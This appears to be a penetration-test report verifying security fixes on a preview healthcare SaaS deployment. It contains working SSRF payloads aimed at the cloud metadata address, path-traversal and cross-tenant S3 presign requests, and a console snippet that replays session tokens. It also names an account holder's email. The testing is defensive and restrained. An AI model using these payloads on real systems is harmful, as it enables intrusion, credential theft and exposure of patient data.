# Security fix verification — securitychanges preview

**Target:** https://securitychanges.preview-sdp.sikkasoft.com
**Date:** 2026-11-18
**Account:** manoj.didwaniya@gmail.com (Super Admin, MCID `D43386`, practices `4-2,4-1,4-0,3,2,1` / cust_ids `4,3,2,1`)
**Method:** Playwright MCP. Logged in through the UI, then replayed authenticated
`fetch` calls from the page context using the app's own `Authorization: Bearer <request_key>`
and `x-sdp-user-ticket` headers. No writes to real records; SSRF probes targeted only
public hosts and the cloud-metadata IP on the preview host.

**Scope limit:** one account under a single master customer (`D43386`). True cross-tenant
(IDOR) confirmation needs a second tenant's real identifiers, which I do not have, so
binding checks that depend on an *existing foreign* record are marked inconclusive, not
passed.

---

## Summary

| Case | Facet | Status |
| --- | --- | --- |
| API-07 | Reset code / payment token printed to stdout | **Not verifiable black-box** (needs server log + CI check) |
| API-20 | `poll/rebuild` all-tenant scan gated to internal ops | **FIXED** (403 for Super Admin) |
| API-20 | `poll/status` (ops) gated | **FIXED** (403) |
| API-20 | Merchant lookups bound to tenant (server-resolved) | **NOT ENFORCED here** — client `merchant_id` forwarded to Payrix; full IDOR inconclusive |
| API-20 | Webhook `compare_digest` / HMAC | Not black-box testable |
| API-21 | `proxy-image` restricted to allow-listed S3 hosts | **NOT FIXED** — fetches arbitrary hosts |
| API-21 | `proxy-image` images-only, no exfiltration | **NOT FIXED** — returns HTML/text as base64 `image/png` |
| API-21 | `proxy-image` no redirects | **NOT FIXED** — follows redirects toward internal IP |
| API-21 | Presign key normalised + tenant-prefix checked | **NOT FIXED** — arbitrary key, `../` traversal, `put_object` all mint |
| API-21 | Presign expiry ≤ 300 s | **PARTIAL** — clamped to 3600 s (1 h), target is 300 s |
| API-21 | `/websites` serves published keys only | **Inconclusive** (no real draft/cache key to test) |
| API-30 | PHI reads / URL mints / denials audited, append-only | **Not verifiable black-box** (needs DB inspection) |

The S3 key-scoping and `proxy-image` hardening are gated behind `S3_TENANT_SCOPE_MODE`,
which the evidence shows is **off** in this environment, so those protections are code-present
but not active. The `poll/rebuild`/`poll/status` gate is not flag-gated and is active.

---

## Evidence

### API-21 — `proxy-image` (SDP-C03 / SSRF)

Arbitrary external host fetched and body returned base64, mislabeled as an image:

```
POST /api/v1/patient-intake/proxy-image  {"url":"https://example.com/"}
=> 200 {"success":true,"data":"data:image/png;base64,PCFkb2N0eXBlIGh0bWw+..."}   # "<!doctype html>"

POST /api/v1/patient-intake/proxy-image  {"url":"https://www.google.com/robots.txt"}
=> 200 {"success":true,"data":"data:image/png;base64,VXNlci1hZ2VudDogKg..."}      # "User-agent: *"
```

Reaches internal / metadata addresses and follows redirects:

```
POST .../proxy-image {"url":"http://169.254.169.254/latest/meta-data/"}
=> "Image fetch failed with status 401"            # request reached the metadata endpoint
POST .../proxy-image {"url":"http://httpbin.org/redirect-to?url=http://169.254.169.254/"}
=> "Image fetch failed with status 403"            # followed the redirect to the metadata IP
```

**Expected when fixed:** non-allow-listed host rejected before any fetch; non-image rejected;
redirects not followed.

### API-21 — S3 presign key scoping / expiry

Only the bucket is checked; the key is not:

```
POST /api/v1/s3/presigned-url {"bucket":"sdp-patient-documents",...}
=> 400 "Bucket 'sdp-patient-documents' is not allowed. Allowed: ['sikkaprime','patientkarma','podownload']"

POST /api/v1/s3/presigned-url {"bucket":"sikkaprime","key":"tenant-99/other/evil.txt","operation":"get_object","expiry":86400}
=> 200  url=https://sikkaprime.s3.amazonaws.com/tenant-99/other/evil.txt?...   # arbitrary key minted

POST /api/v1/s3/presigned-url {"bucket":"sikkaprime","key":"../../etc/passwd",...}
=> 200  url=https://sikkaprime.s3.amazonaws.com/../../etc/passwd?...           # traversal not normalised

POST /api/v1/s3/presigned-url {"bucket":"sikkaprime","key":"some/foreign/key.pdf","operation":"put_object",...}
=> 200  write URL minted for arbitrary key
```

Expiry: requested 86400 s, granted URL lifetime **3600 s** (`Expires` epoch − now). Clamped,
but not to the 300 s target.

### API-20 — Payrix onboarding

```
GET /api/v1/onboarding/boarding-status/4-2     => 200  {Status:"Boarded", merchant_id:"t1_mer_...", entity_id:"t1_ent_..."}  # own tenant
GET /api/v1/onboarding/boarding-status/99-9    => 200  {Success:false,"No onboarding record found for practice 99-9"}        # nonexistent, not proof of binding
GET /api/v1/onboarding/status/live/MERCHANT_FAKE_123 => 200 {ErrorMessage:"Payrix returned HTTP 401"}                        # client merchant_id forwarded to Payrix, no local ownership reject
POST /api/v1/onboarding/poll/rebuild {}        => 403  "Insufficient permissions"   # FIXED: all-tenant scan gated
GET  /api/v1/onboarding/poll/status            => 403  "Insufficient permissions"   # FIXED: ops-only gate
POST /api/v1/onboarding/poll/status {}         => 200  "Merchant status queued for immediate poll"  # per-tenant action, allowed
```

Binding verdict: the ops privilege gates are enforced; the per-merchant/practice tenant
binding appears off (fake merchant forwarded upstream instead of a local ownership 404).
Proving actual cross-tenant read needs a second tenant's existing `practice_id`/`merchant_id`.

---

## Penetration / exploitation proof (why each FAIL is a real FAIL)

### API-21 presign — the signed URL actually works against S3

Minted a URL for a key I do not own, then requested it directly from AWS:

```
GET https://sikkaprime.s3.amazonaws.com/pentest-nonexistent-<ts>/proof.txt?AWSAccessKeyId=...&Signature=...&x-amz-security-token=...&Expires=...
=> HTTP 404
<Error><Code>NoSuchKey</Code><Message>The specified key does not exist.</Message>
       <Key>pentest-nonexistent-<ts>/proof.txt</Key></Error>
```

`NoSuchKey` (404), **not** `SignatureDoesNotMatch`/`AccessDenied` (403). AWS accepted the
signature and the temporary STS credentials; the request failed only because the object is
absent. So the minted credential grants access to **any** key in `sikkaprime`, with no IAM
prefix restriction behind it. The app-level tenant-prefix check (`S3_TENANT_SCOPE_MODE`) is
the only control that would stop cross-tenant reads, and it is off. An attacker who supplies
a real key gets the object; a `put_object` URL (also minted) would overwrite it.

I deliberately did **not** read or enumerate any real tenant key — that would be reading
real PHI. Proving the signature is honored against a non-existent key is sufficient to show
the access-control bypass without a breach.

### API-21 proxy-image — full SSRF + content exfiltration

Decoded the base64 the endpoint returned for `url: https://example.com/`: the complete,
unmodified page HTML (`<!doctype html>...<script src=/s.js></script>`), labeled
`data:image/png`. It is a general "fetch any URL and hand me the bytes" proxy, server-side,
authenticated as the SDP backend. Combined with the redirect-following shown earlier, an
attacker uses it to reach internal-only services and read their responses.

I stopped short of harvesting cloud-metadata IAM credentials (the classic next step). The
earlier probes already showed the request reaches `169.254.169.254`; actually extracting live
credentials would be a genuinely destructive action, so I did not.

### API-20 status/live — ownership not checked before the upstream call

A fabricated `merchant_id` was forwarded to Payrix (returned "Payrix returned HTTP 401")
rather than rejected locally. The server does not confirm the caller owns the merchant before
acting on it. Full cross-tenant confirmation needs a second tenant's real `merchant_id`
(high-entropy `t1_mer_...`, so not enumerable) or an existing foreign `practice_id` for
`boarding-status`; I have only MCID `D43386`, so this stays FAIL-on-behavior, inconclusive
on full cross-tenant read.

## Re-run under a different selected practice (practice_id `2`)

Switched the practice selector to `2 — LARGE TEST DATABASE` (cust_id `2`, still MCID
`D43386`) and repeated the cases. Results are identical, confirming the findings are
systemic rather than tied to one practice:

| Case | practice 4-2 | practice 2 |
| --- | --- | --- |
| proxy-image arbitrary host (example.com) | base64 body returned | base64 body returned |
| proxy-image metadata IP reached | yes (401) | yes (401) |
| presign bucket allow-list | 400 rejected | 400 rejected |
| presign foreign key | 200 minted | 200 minted |
| presign `../../etc/passwd` | 200 minted | 200 minted |
| presign put_object foreign key | 200 minted | 200 minted |
| poll/rebuild | 403 | 403 |
| poll/status (GET) | 403 | 403 |
| status/live fake merchant | forwarded to Payrix | forwarded to Payrix |

**Extra finding — selected practice is ignored by boarding-status.** While the selected
practice was `2`, `GET /api/v1/onboarding/boarding-status/4-2` still returned practice 4-2's
full detail (`merchant_id t1_mer_6ae876582280d672c801c6d`, `entity_id ...`). The route is
keyed purely by the path `practice_id`; it does not bind to the currently selected practice.
Both practices are inside MCID `D43386`, so this is not yet a cross-tenant breach — but it
shows there is no selected-practice (or provable MCID) binding on the lookup, which is the
same gap API-20 is meant to close. A foreign-MCID `practice_id` is needed to confirm whether
it also crosses tenants.

## How to reproduce

1. Log in to the target in a browser, open DevTools console.
2. Build the auth headers from session storage:
   ```js
   const a = JSON.parse(sessionStorage.getItem('authData'));
   const H = {'Authorization':'Bearer '+a.request_key, 'x-sdp-user-ticket':a.sdp_user_ticket, 'Content-Type':'application/json'};
   ```
3. Replay any request above with `fetch('/api/v1'+path, {method, headers:H, body})` and read the response.
4. To check a fix, repeat the identical call after the flag/migration is applied and confirm
   the "Expected when fixed" behavior.

## Not verifiable from the browser

- **API-07** — the leak is `print(...)` to stdout. No client-visible signal. Check the app
  logs after a `forgot-password` / `SaveCard` call, and confirm the `ruff T201` CI job fails
  when a `print` is re-added to `licenceServer.py` / `dejavoo_service.py`.
- **API-30** — audit rows live in the DB. The probe traffic above (PHI reads, presign mints,
  the 403 denials) is itself a ready-made sample: query the audit store for rows from this
  session, confirm IDs-only (no body/query), and test that the app DB role cannot `UPDATE`/`DELETE`
  an audit row (append-only).
